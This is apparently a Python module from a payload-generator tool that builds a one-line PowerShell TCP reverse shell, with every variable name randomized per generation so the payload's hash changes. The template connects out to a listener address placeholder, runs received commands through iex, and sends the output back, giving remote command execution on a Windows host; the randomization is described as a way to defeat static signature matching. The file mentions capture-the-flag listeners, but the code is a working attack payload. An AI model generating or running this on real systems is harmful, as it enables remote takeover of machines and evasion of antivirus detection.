"""PowerShell reverse shell with per-execution variable randomization.

Targets PowerShell 5+ (default on Windows 10/11). Uses ASCII encoding
on the network stream - matches what most CTF listeners (nc, this
tool's listener, socat default) expect.

Every variable in the script ($client, $stream, $bytes, ...) becomes a
fresh random identifier on each generation, so the static-bytes hash of
the payload changes every time.
"""

from payloads.base import Payload


class PowerShellObfuscated(Payload):
    name = "powershell_obfuscated"
    os = "windows"
    category = "terminal"
    description = "PowerShell TCP reverse shell with randomized variable names."
    language = "powershell"

    # Eight independent random vars: client, stream, byte buffer, read
    # length, decoded data, sendback, sendback+prompt, encoded bytes.
    vars = ["VAR_C", "VAR_S", "VAR_B", "VAR_I", "VAR_D", "VAR_R", "VAR_R2", "VAR_O"]

    # Wrapped in `powershell -nop -c "..."` for one-shot copy-paste.
    # Note: `0..65535|%{0}` uses PowerShell's ForEach-Object alias `%`
    # with the script-block `{0}`; Python's str does NOT touch curly
    # braces here because we use .replace(), not .format().
    template = (
        "powershell -nop -c \""
        "${{VAR_C}} = New-Object System.Net.Sockets.TCPClient('{{LIP}}',{{LPORT}});"
        "${{VAR_S}} = ${{VAR_C}}.GetStream();"
        "[byte[]]${{VAR_B}} = 0..65535|%{0};"
        "while((${{VAR_I}} = ${{VAR_S}}.Read(${{VAR_B}}, 0, ${{VAR_B}}.Length)) -ne 0)"
        "{"
        "${{VAR_D}} = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(${{VAR_B}},0, ${{VAR_I}});"
        "${{VAR_R}} = (iex ${{VAR_D}} 2>&1 | Out-String );"
        "${{VAR_R2}} = ${{VAR_R}} + 'PS ' + (pwd).Path + '> ';"
        "${{VAR_O}} = ([text.encoding]::ASCII).GetBytes(${{VAR_R2}});"
        "${{VAR_S}}.Write(${{VAR_O}},0,${{VAR_O}}.Length);"
        "${{VAR_S}}.Flush()"
        "};"
        "${{VAR_C}}.Close()"
        "\""
    )
